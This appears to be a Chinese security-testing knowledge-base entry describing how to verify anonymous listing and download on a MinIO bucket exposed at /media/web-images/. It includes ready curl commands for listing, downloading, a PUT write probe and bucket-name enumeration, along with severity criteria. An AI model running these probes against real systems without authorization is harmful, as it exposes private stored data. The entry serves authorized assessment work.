# MinIO 桶 /media/web-images/ 匿名列举 + 对象匿名下载

> 同族参考：kb#569（S3 ListBucketResult 匿名列举，nginx 前置反代）、kb#1007（AWS S3 自定义域名桶）、kb#1385（MinIO path-style 桶跨租户）。
> **阴性对照必看**：kb#293 —— 许多「200 就以为泄露」其实是 SPA 索引页回落，必须判 XML 本体里是否真有 `<ListBucketResult>`。

## 原理
应用把对象存储以**路径式反代**暴露在站点同源下：`/media/<bucket>/` → MinIO/S3。
若桶策略为 `s3:GetObject` + `s3:ListBucket` 允许匿名（`Principal: *`），则任何人都能：

1. `GET /media/<bucket>/?list-type=2` → 返回 `ListBucketResult`：全部 Key / ETag / Size / LastModified / Owner；
2. `GET /media/<bucket>/<key>` → 直接下载对象内容。

对象清单本身就是暴露面地图（会话截图、头像、订单凭证、备份包、上传残留的 .php/.zip/.sql 都常常在桶里）。

## 前置条件
- 目标同源路径存在 `/media/<bucket>/` 这类前缀（也可 `/<bucket>/`、`/oss/`、`/static/`、`/upload/`）。
- 零凭据：无 Cookie / 无 Authorization / 无 AK-SK / 无签名 URL。
- **必须 `curl --noproxy '*'` 直连**（本机/平台代理会让 200 变 403/502/000）。
- 有 Cloudflare 前置时，直连源站带 `Host:` 更稳，且顺带证「不依赖 CDN 绕过」。

## 复现（五步，含阴性/边界）
```bash
IP='<源站IP>'; H='<已绑定域名>'; T='https://<公网域名>'; UA='Mozilla/5.0 ... Chrome/131.0.0.0'

# ① 主判据：匿名列举（判 XML 本体，不看状态码）
curl -sk --noproxy '*' -H "Host: $H" "https://$IP/media/web-images/?list-type=2"
#   命中：HTTP/2 200 / application/xml / ~3.9KB
#   <?xml version="1.0" encoding="UTF-8"?><ListBucketResult xmlns="http://s3.amazonaws.com/doc/2006-03-01/">
#     <Name>web-images</Name><KeyCount>17</KeyCount><IsTruncated>false</IsTruncated>
#     ...<Owner><ID>02d6...</ID><DisplayName>minio</DisplayName></Owner>...
#   反例：200 但正文是 HTML/SPA 索引页 → 不是桶（见 kb#293）

# ② 对象匿名下载
curl -sk --noproxy '*' -H "Host: $H" -o obj.bin -D- \
  "https://$IP/media/web-images/<某个 Key>"
#   命中：200 + 该对象的 content-type/etag，正文为对象真实内容

# ③ 公网面复现（证影响面，不依赖源站绕过）
curl -sk --noproxy '*' "https://$T/media/web-images/" | head -c 200
#   命中：200 / application/xml，同样 <ListBucketResult>

# ④ 写面边界（决定定级，必做且只发一次）
printf 'probe' | curl -sk --noproxy '*' -X PUT --data-binary @- -H "Host: $H" \
  -o put.xml -w '%{http_code}\n' "https://$IP/media/web-images/probe.txt"
#   403 + <Error><Code>AccessDenied</Code> ⇒ 只读泄露（medium）；200 ⇒ 升级为可写入（high/critical）

# ⑤ 相邻桶名对照（证这是单桶配置而非全站开放）
for b in media static upload avatar public backup data; do
  printf '%s ' "$b"; curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' \
    -H "Host: $H" "https://$IP/media/$b/?list-type=2"; done
#   期望：其余 403 AccessDenied，仅目标桶 200
```

## 判据表
| 现象 | 结论 |
|---|---|
| 200 + `<ListBucketResult>` + `<KeyCount>` | 匿名可列举，成立 |
| 200 但正文是 SPA/HTML | 假阳性（回落页），**不是**桶 |
| 对象 GET 200 + 真实 content-type/etag | 匿名可读，成立 |
| PUT → 403 AccessDenied | 仅读+列举 → medium |
| PUT → 200 | 可写 → 升 high/critical（可挂钓鱼页/存储滥用/覆盖业务资源） |
| 403 `AccessDenied` 但存在 `<Error><Code>` XML | 桶存在但策略已收紧（可作资产指纹，非漏洞） |

## 失败常见原因
1. **走代理** → 200 变 403/502/000，是本类最高频假阴性。
2. 只看状态码不看 XML 本体 → 把 SPA 回落/nginx 兜底页当泄露。
3. 用 `Host` 与证书不匹配的域名 → TLS 失败；源站直连用 `-k` + 已绑定 Host。
4. 只试 `/media/`，不试 `/media/<bucket>/`、`/media/<bucket>/?list-type=2`、`/media/<bucket>/?prefix=`、`/?delimiter=/`。
5. 桶名前缀猜错 → 从响应体里的图片/附件 URL、JS 里的 `src`、接口返回的 `url` 字段反推。

## 影响与边界（诚实）
- 泄露的是**对象清单 + 对象内容**（本例 17 个对象、Owner DisplayName=minio 暴露存储产品与租户 ID）。
- 桶内若出现 `.php/.phtml/.htaccess` 等敏感后缀，**先分清是不是本方探针产物**：
  以 `application/octet-stream` + `X-Content-Type-Options: nosniff` 返回即未解析、不构成 RCE。
- 不写：未做 PUT/DELETE/ACL，未批量下载，只做定性抽样。